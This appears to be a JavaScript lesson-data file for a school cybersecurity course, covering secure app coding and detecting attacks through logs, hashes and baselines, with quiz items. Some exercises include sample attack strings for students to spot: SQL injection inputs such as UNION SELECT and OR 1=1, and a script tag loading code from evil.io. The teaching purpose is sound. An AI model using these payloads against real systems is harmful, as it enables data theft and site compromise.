      why: 'Parameterized queries send input separately, so it can never become part of the SQL command.' },
    { t: 'spot', title: 'Code review', mono: true, q: 'Tap each line of code that is unsafe.',
      lines: ['query = "SELECT * FROM grades WHERE id = " + userInput', 'db.run("SELECT * FROM grades WHERE id = ?", [userInput])', 'page.innerHTML = comment', 'page.textContent = comment', 'const API_KEY = "sk_live_9f8a7b6c5d"', 'if (!user.ownsRecord(id)) return deny()'],
      c: [0, 2, 4], hint: 'Look for input glued into SQL, input put into the page as HTML, and secrets written in the code.',
      why: 'Gluing input into SQL allows injection, innerHTML can run a script (XSS), and a key written in code can leak. The parameterized query, textContent and ownership check are the safe versions.' },
    { t: 'sort', q: 'Should a zip code field accept this input? (Allow list: exactly 5 digits.)', bins: ['Accept', 'Reject'],
      items: [['92618', 0], ['9261', 1], ['92618\' OR 1=1 --', 1], ['10001', 0], ['ABCDE', 1], ['9 2 6 1 8', 1]],
      why: 'An allow list accepts only exactly 5 digits. Everything else, including attacks, is rejected.' },
    { t: 'mc', q: 'Why is an allow list usually better than a block list for input validation?', a: ['It is easier to list what is OK than every possible attack', 'It makes the app run faster', 'It removes the need for HTTPS', 'Block lists are illegal'], c: 0,
      why: 'Attackers keep inventing new bad inputs, but the set of good inputs (like 5 digits) stays small.' },
    { t: 'mc', q: 'A login page shows: "Error: table USERS column PW_HASH not found in database prod_school." What is the problem?', a: ['The error reveals internal details that help attackers', 'The error is too short', 'The page needs more colors', 'Nothing, detailed errors are good for users'], c: 0,
      why: 'Show users a generic message and keep details in logs. Detailed errors leak database names and structure.' },
    { t: 'type', q: 'Turning characters like the less-than sign into harmless text before showing them on a page, to stop XSS, is called output ___. Type the missing word.', ans: ['encoding', 'escaping'], ph: 'one word',
      hint: 'It "encodes" the output.', why: 'Output encoding makes a script show as plain text instead of running.' },
    { t: 'multi', q: 'Which are parts of building apps securely? Choose all that apply.', a: ['Keeping libraries and frameworks updated', 'Code reviews and security scans', 'Planning security from the start', 'Putting API keys in a public code repository', 'Showing full error details to every visitor'],
      c: [0, 1, 2], why: 'Patching, testing and secure design are good practice. Public secrets and detailed errors help attackers.' },
    { t: 'mc', q: 'A developer uploads code to a public website, and it includes the database password. What should happen?', a: ['Change (rotate) the password right away and remove secrets from code', 'Nothing, nobody reads code', 'Make the password longer next year', 'Delete the website'], c: 0,
      why: 'Once a secret is public, assume it is stolen. Rotate it and keep secrets in a secure vault or environment settings.' },
    { t: 'order', q: 'Put these app-building steps in a secure order.', items: ['Plan the security requirements', 'Write the code', 'Review the code and run security scans', 'Fix the problems found', 'Release the app and keep patching it'],
      why: 'Secure by design: plan security first, test before release, and keep updating after.' },
    { t: 'mc', q: 'A company hires a team to attack its app, with permission, to find weaknesses before criminals do. What is this?', a: ['A penetration test', 'A DDoS attack', 'Phishing', 'A data breach'], c: 0,
      why: 'Penetration testers are authorized ethical hackers. Permission is what makes it legal.' },
    { t: 'mc', q: 'AP-style: A website shows each user\'s comment on a public page. Which control best prevents cross-site scripting?', a: ['Encode the comments as plain text before showing them', 'Encrypt the database', 'Use a longer admin password', 'Add a CAPTCHA to the home page'], c: 0,
      why: 'Output encoding turns any script in a comment into harmless text for every viewer.' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"The main defense against SQL injection is…","a":["Parameterized queries","Output encoding","A bigger server","Hiding the form"],"c":0},
    {"q":"The main defense against XSS is…","a":["Output encoding","Parameterized queries","A guest network","Antivirus"],"c":0},
    {"q":"An allow list…","a":["Accepts only known-good input","Blocks only known-bad input","Allows everything","Encrypts input"],"c":0},
    {"q":"A penetration test is legal when…","a":["The owner gave permission","You are curious","It is a weekend","You use a VPN"],"c":0}
  ] } }
});

CY.lesson({
  id: '5.6', title: 'Detecting Attacks on Data and Applications', tagline: 'App logs, audit logs, file integrity, hashes and baselines',
  goal: 'Use application logs, database audit logs and file hashes to detect attacks on data and apps, and compare activity to a normal baseline.',
  learn: [
    { h: 'Where the evidence is', html: `<ul><li><b>Application / web logs:</b> every request, login and error (look for injection patterns and many errors).</li><li><b>Database audit logs:</b> who read or changed which records, and when.</li><li><b>File integrity monitoring (FIM):</b> alerts when important files change unexpectedly.</li><li><b>Data loss prevention (DLP):</b> watches for sensitive data (like SSNs) leaving the organization.</li></ul>` },
    { h: 'Baselines: know normal', html: `<p>A <b>baseline</b> is a picture of normal activity. Anything far from it is worth a look:</p>
      <ul><li>A teacher account normally views 30 records a day; today it exported 4,000.</li><li>Logins usually come from the school; tonight one came from another country at 3 a.m.</li><li>The app usually has 5 errors an hour; now it has 900, all from one address.</li></ul>`,
      scene: { table: [['Account', 'Normal records viewed / day', 'Today'], ['t.wilson (teacher)', '25 to 40', '31'], ['c.ramos (counselor)', '40 to 70', '4,812 (exported at 02:14)'], ['a.kim (office)', '60 to 100', '84']] },
      tip: 'c.ramos is far outside the baseline, at a strange time. That could be a stolen account exfiltrating data.' },
    { h: 'Hashes prove integrity', html: `<p>A <b>hash</b> of a file is like a fingerprint. If even one character changes, the hash is completely different. Defenders:</p>
      <ul><li>Compare a download's hash to the hash the maker published.</li><li>Store hashes of important files and re-check them (that is what FIM does).</li><li>Use hashes in investigations to prove evidence was not changed.</li></ul>`,
      scene: { log: ['grades_export.csv   SHA-256: 3f9a...c21e   (Monday)', 'grades_export.csv   SHA-256: 3f9a...c21e   (Tuesday)  same → unchanged', 'login.php           SHA-256: 8b02...77d0   (Monday)', 'login.php           SHA-256: e41c...09ab   (Tuesday)  DIFFERENT → changed!'] } }
  ],
  vocab: [['audit log', 'a record of who read or changed data', 'registro de auditoría'], ['baseline', 'what normal activity looks like', 'línea base'],
    ['file integrity monitoring', 'alerts when important files change', 'monitoreo de integridad de archivos'], ['hash', 'a fingerprint of data that changes if the data changes', 'hash (función resumen)'],
    ['data loss prevention', 'tools that stop sensitive data from leaving', 'prevención de pérdida de datos'], ['exfiltration', 'secretly sending stolen data out', 'exfiltración'],
    ['anomaly', 'something different from normal', 'anomalía']],
  frames: ['This activity is outside the baseline because ___.', 'The hash changed, so ___.', 'The audit log shows ___ at ___.'],
  recap: 'Read app logs for injection and error floods, audit logs for unusual data access, and file hashes for changes. Compare everything to a baseline of normal.',
  challenges: [
    { t: 'spot', title: 'Web application log', mono: true, q: 'Tap each request that shows an attack on the app.',
      lines: ['10:01 200 GET /search?q=volcano+project', "10:03 500 GET /search?q=' UNION SELECT username,pw_hash FROM users --", '10:04 200 GET /library/hours', '10:05 500 GET /search?q=1\' AND SLEEP(5) --', '10:06 200 POST /comment text=Great idea!', '10:07 200 POST /comment text=<script src=//evil.io/x.js></script>'],
      c: [1, 3, 5], hint: 'Look for SQL words and quotes, and script tags.',
      why: 'Two SQL injection attempts (UNION SELECT and SLEEP) and one XSS comment. The others are normal requests.' },
    { t: 'mc', scene: { table: [['Account', 'Normal records viewed / day', 'Today'], ['t.wilson (teacher)', '25 to 40', '31'], ['c.ramos (counselor)', '40 to 70', '4,812 (exported at 02:14)'], ['a.kim (office)', '60 to 100', '84']] },
      q: 'Which account should be investigated?', a: ['c.ramos', 't.wilson', 'a.kim', 'None of them'], c: 0,
      why: 'c.ramos is far above the baseline and exported data at 2 a.m., a sign of a stolen account or insider exfiltration.' },
    { t: 'mc', q: 'The hash of login.php was 8b02...77d0 on Monday and e41c...09ab on Tuesday. Nobody approved a change. What does this tell you?', a: ['The file was changed, possibly by an attacker', 'The file is the same', 'The server is faster', 'The hash function broke'], c: 0,
      why: 'Any change to a file changes its hash. An unapproved change to a login page could be an attacker stealing passwords.' },
    { t: 'type', q: 'A picture of what normal activity looks like, used to spot unusual activity, is called a ___. Type the word.', ans: ['baseline', 'base line'], ph: 'one word',
      hint: 'It is the "base" you compare against.', why: 'Without a baseline, you cannot tell what is unusual.' },
    { t: 'sort', q: 'Which tool would detect it?', bins: ['File integrity monitoring', 'Database audit log', 'Data loss prevention'],
      items: [['An attacker changes the login page code', 0], ['A user views 3,000 student records in one hour', 1], ['An email with 500 Social Security numbers is being sent outside the school', 2], ['A system file is replaced with a different version', 0], ['Someone changes 40 grades at midnight', 1], ['A spreadsheet of student IDs is uploaded to a personal cloud drive', 2]],
      why: 'FIM watches files, audit logs track data reads and changes, and DLP watches sensitive data leaving.' },
    { t: 'spot', title: 'Database audit log', mono: true, q: 'Tap each line that should be investigated.',
      lines: ['08:15 t.wilson  UPDATE grade  student 2210  B → B+', '08:20 t.wilson  SELECT  class roster (period 3)', '23:52 s.park    UPDATE grade  student 2210  D → A', '23:52 s.park    UPDATE grade  student 2211  F → A', '23:53 s.park    UPDATE grade  student 2212  F → A', '09:10 a.kim     SELECT  attendance today'],
      c: [2, 3, 4], hint: 'Look for odd times, many changes in a row, and changes that look too good.',
      why: 's.park changed three failing grades to A in one minute near midnight. The teacher\'s single daytime change and normal reads are expected.' },
    { t: 'mc', q: 'You download a program. The website lists its SHA-256 hash. Your file\'s hash is different. What should you do?', a: ['Do not run it; the file may be corrupted or tampered with', 'Run it anyway', 'Rename the file', 'Download it again from a random mirror and run it without checking'], c: 0,
      why: 'A different hash means the file is not the one the maker published.' },
    { t: 'multi', q: 'Which are signs of an attack on an application? Choose all that apply.', a: ['Hundreds of database errors from one address in a few minutes', 'Requests containing UNION SELECT or script tags', 'A user downloading far more records than their baseline', 'A normal number of logins during school hours', 'A scheduled backup at 1 a.m. every night'],
      c: [0, 1, 2], why: 'Error floods, injection patterns and huge downloads are warning signs. Normal logins and scheduled backups are expected.' },
    { t: 'order', q: 'Put the response to a suspected data theft in order.', items: ['Notice the alert: an account exported 5,000 records at 2 a.m.', 'Check the audit log and compare to the baseline', 'Disable the account to contain the incident', 'Find out what data was taken and how', 'Notify the people affected, as the law requires, and fix the weakness'],
      why: 'Detect, confirm, contain, investigate, then notify and fix.' },
    { t: 'mc', q: 'Why do investigators record the hash of evidence files (like a copied hard drive) when they collect them?', a: ['To prove later that the evidence was not changed', 'To make the files smaller', 'To encrypt the evidence', 'To speed up the computer'], c: 0,
      why: 'If the hash still matches later, the evidence is exactly what was collected.' },
    { t: 'sort', q: 'Normal or suspicious?', bins: ['Normal', 'Suspicious'],
      items: [['A teacher updates 25 grades on the last day of the term', 0], ['An office account exports the whole student database at 3 a.m.', 1], ['900 failed logins to the app from one address', 1], ['The nightly backup job reads all records at 1 a.m. as scheduled', 0]],
      why: 'Compare each event to what is expected: scheduled jobs and end-of-term grading are normal; mass exports and error floods are not.' },
    { t: 'mc', q: 'AP-style: Which control would most quickly alert a school that an attacker modified its website\'s login page?', a: ['File integrity monitoring on the web server', 'A guest Wi-Fi network', 'A data classification policy', 'Security awareness posters'], c: 0,
      why: 'FIM compares file hashes and alerts when an important file changes unexpectedly.' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"A record of who read or changed data is…","a":["An audit log","A firewall","A certificate","A VLAN"],"c":0},
    {"q":"If a file changes, its hash…","a":["Changes completely","Stays the same","Gets shorter","Is deleted"],"c":0},
    {"q":"What is a baseline?","a":["A picture of normal activity","A type of malware","An encryption key","A Wi-Fi standard"],"c":0},
    {"q":"Which tool watches for sensitive data leaving the organization?","a":["DLP","FIM","DNS","MDM"],"c":0}
  ] } }
});
})(typeof window !== 'undefined' ? window.CY : globalThis.CY);
